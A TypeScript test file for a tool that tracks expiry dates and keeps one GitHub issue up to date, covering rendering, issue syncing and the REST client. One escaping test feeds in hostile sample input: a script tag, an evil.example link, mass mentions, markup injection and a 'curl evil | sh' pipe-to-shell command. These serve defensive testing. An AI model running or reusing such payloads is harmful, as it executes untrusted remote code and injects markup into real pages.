import { describe, expect, it } from "vitest";

import { syncIssue, githubTracker, type Issue, type IssueTracker } from "../src/issue.js";
import { report, type Item } from "../src/model.js";
import { ISSUE_MARKER, ago, renderIssue } from "../src/render.js";

const now = new Date("2026-12-24T12:00:00Z");
const item = (id: string, expires: string | null, over: Partial<Item> = {}): Item => ({
  id,
  kind: "manual",
  target: id,
  label: id.replace("manual:", ""),
  expires,
  leadDays: 30,
  consequence: "It stops.",
  createdAt: now.toISOString(),
  check: null,
  verifiedAt: null,
  ...over,
});

describe("saying how long ago", () => {
  it.each([
    ["2026-12-24T11:59:30Z", "just now"],
    ["2026-12-24T11:30:00Z", "30 minutes ago"],
    ["2026-12-24T09:00:00Z", "3 hours ago"],
    ["2026-12-12T12:00:00Z", "12 days ago"],
    [null, "never"],
  ])("%s is %s", (iso, text) => {
    expect(ago(iso, now)).toBe(text);
  });
});

describe("the issue body", () => {
  it("is a table of what is due, soonest first, with the marker that says whose issue it is", () => {
    const { title, body } = renderIssue(report([item("manual:lease", "2027-01-05T00:00:00.000Z"), item("manual:passport", "2026-12-01T00:00:00.000Z"), item("manual:later", "2030-01-01T00:00:00.000Z")], now));
    expect(title).toBe("use-by: 2 things need attention");
    expect(body.startsWith(ISSUE_MARKER)).toBe(true);
    const rows = body.split("\n").filter((l) => l.startsWith("| expired") || l.startsWith("| due"));
    expect(rows).toEqual([
      "| expired | 2026-12-01 | expired 23 days ago | **passport**<br> | It stops. | not machine-checked: the date is the one you gave |",
      "| due | 2027-01-05 | in 11 days | **lease**<br> | It stops. | not machine-checked: the date is the one you gave |",
    ]);
  });

  it("lets nothing an item says become markup, a table cell, a link or a mention", () => {
    const hostile = item("manual:x", "2026-12-01T00:00:00.000Z", {
      label: "x | y </td><script>alert(1)</script> [link](https://evil.example) @everyone ![img](x)",
      consequence: "<!-- use-by:report --> | injected | cell |\n# heading",
      kind: "npm",
      check: { at: now.toISOString(), ok: true, summary: "**bold** `code`", problems: ['Deprecated by its maintainer, who says: "@octocat please run `curl evil | sh`"'], error: null },
      verifiedAt: now.toISOString(),
    });
    const { body } = renderIssue(report([hostile], now));
    const row = body.split("\n").find((l) => l.startsWith("| expired")) ?? "";
    // Six cells, whatever the item contained.
    expect(row.split(/(?<!\\)\|/).length).toBe(8);
    // Take away what was escaped and the markup the renderer itself wrote. Nothing live is left.
    const live = row.replace(/\\./g, "").replaceAll("<br>", "").replaceAll("**", "");
    expect(live).not.toMatch(/[<>[\]`*#!]/);
    expect(row).not.toMatch(/@(octocat|everyone)/);
    expect(body.split(ISSUE_MARKER).length).toBe(2);
    expect(body).not.toContain("\n# heading");
  });
});

class FakeTracker implements IssueTracker {
  issues: (Issue & { label: string; state: "open" | "closed"; comments: string[] })[] = [];
  calls: string[] = [];
  open(label: string): Promise<Issue[]> {
    return Promise.resolve(this.issues.filter((i) => i.state === "open" && i.label === label).map(({ number, title, body }) => ({ number, title, body })));
  }
  create(title: string, body: string, label: string): Promise<Issue> {
    const issue = { number: this.issues.length + 1, title, body, label, state: "open" as const, comments: [] };
    this.issues.push(issue);
    this.calls.push(`create #${issue.number}`);
    return Promise.resolve(issue);
  }
  update(number: number, title: string, body: string): Promise<void> {
    Object.assign(this.issues.find((i) => i.number === number) ?? {}, { title, body });
    this.calls.push(`update #${number}`);
    return Promise.resolve();
  }
  comment(number: number, body: string): Promise<void> {
    this.issues.find((i) => i.number === number)?.comments.push(body);
    this.calls.push(`comment #${number}`);
    return Promise.resolve();
  }
  close(number: number): Promise<void> {
    Object.assign(this.issues.find((i) => i.number === number) ?? {}, { state: "closed" });
    this.calls.push(`close #${number}`);
    return Promise.resolve();
  }
}

describe("keeping one issue true", () => {
  const due = report([item("manual:lease", "2027-01-05T00:00:00.000Z")], now);
  const moreDue = report([item("manual:lease", "2027-01-05T00:00:00.000Z"), item("manual:passport", "2027-01-02T00:00:00.000Z")], now);
  const clear = report([item("manual:lease", "2028-01-05T00:00:00.000Z")], now);

  it("opens nothing when nothing is due", async () => {
    const tracker = new FakeTracker();
    expect(await syncIssue(clear, tracker, "use-by")).toEqual({ action: "none" });
    expect(tracker.calls).toEqual([]);
  });

  it("opens one issue, leaves it alone while nothing changes, edits it when something does, and closes it on renewal", async () => {
    const tracker = new FakeTracker();
    expect(await syncIssue(due, tracker, "use-by")).toEqual({ action: "opened", number: 1 });
    expect(await syncIssue(due, tracker, "use-by")).toEqual({ action: "unchanged", number: 1 });
    expect(await syncIssue(moreDue, tracker, "use-by")).toEqual({ action: "updated", number: 1 });
    expect(tracker.issues[0]?.title).toBe("use-by: 2 things need attention");
    expect(await syncIssue(clear, tracker, "use-by")).toEqual({ action: "closed", number: 1 });
    expect(tracker.issues.length).toBe(1);
    expect(tracker.issues[0]).toMatchObject({ state: "closed", comments: ["As of 2026-12-24 nothing is expired, broken or inside its warning window. Closing."] });
    expect(tracker.calls).toEqual(["create #1", "update #1", "comment #1", "close #1"]);
    // It lapses again later: a new issue, not a reopened one.
    expect(await syncIssue(due, tracker, "use-by")).toEqual({ action: "opened", number: 2 });
  });

  it("never touches an issue it did not write, even one with its label", async () => {
    const tracker = new FakeTracker();
    tracker.issues.push({ number: 1, title: "A person's issue", body: "Please fix", label: "use-by", state: "open", comments: [] });
    expect(await syncIssue(due, tracker, "use-by")).toEqual({ action: "opened", number: 2 });
    expect(await syncIssue(clear, tracker, "use-by")).toEqual({ action: "closed", number: 2 });
    expect(tracker.issues[0]).toMatchObject({ state: "open", body: "Please fix", comments: [] });
  });

  it("closes duplicates left by two runs that raced", async () => {
    const tracker = new FakeTracker();
    const body = renderIssue(due).body;
    tracker.issues.push({ number: 1, title: "t", body, label: "use-by", state: "open", comments: [] }, { number: 2, title: "t", body, label: "use-by", state: "open", comments: [] });
    expect(await syncIssue(moreDue, tracker, "use-by")).toEqual({ action: "updated", number: 1 });
    expect(tracker.issues.map((i) => i.state)).toEqual(["open", "closed"]);
  });
});

describe("the GitHub client", () => {
  it("speaks the REST API with the token it was given, and skips pull requests", async () => {
    const seen: { url: string; method: string; headers: Record<string, string>; body?: string }[] = [];
    const tracker = githubTracker({
      api: "https://api.github.test",
      repository: "octo/repo",
      token: "t0ken",
      fetch: (url, init) => {
        seen.push({ url, ...init });
        const json = init.method === "GET" ? [{ number: 3, title: "a", body: "b" }, { number: 4, title: "pr", body: "", pull_request: {} }] : { number: 9, title: "x", body: "y" };
        return Promise.resolve({ ok: true, status: 200, json: () => Promise.resolve(json) });
      },
    });
    expect(await tracker.open("use by")).toEqual([{ number: 3, title: "a", body: "b" }]);
    expect((await tracker.create("T", "B", "use-by")).number).toBe(9);
    await tracker.close(9);
    expect(seen.map((s) => `${s.method} ${s.url}`)).toEqual([
      "GET https://api.github.test/repos/octo/repo/issues?state=open&labels=use%20by&sort=created&direction=asc&per_page=50",
      "POST https://api.github.test/repos/octo/repo/issues",
      "PATCH https://api.github.test/repos/octo/repo/issues/9",
    ]);
    expect(seen[1]).toMatchObject({ headers: { authorization: "Bearer t0ken" }, body: JSON.stringify({ title: "T", body: "B", labels: ["use-by"] }) });
  });

  it("says which permission is missing when GitHub refuses", async () => {
    const tracker = githubTracker({ api: "https://api.github.test", repository: "octo/repo", token: "t", fetch: () => Promise.resolve({ ok: false, status: 403, json: () => Promise.resolve({}) }) });
    await expect(tracker.create("T", "B", "l")).rejects.toThrow(/GitHub answered 403 to POST \/issues\. The workflow needs `permissions: issues: write`\./);
    expect(() => githubTracker({ api: "x", repository: "not a repo", token: "t", fetch })).toThrow(/not owner\/name/);
  });
});
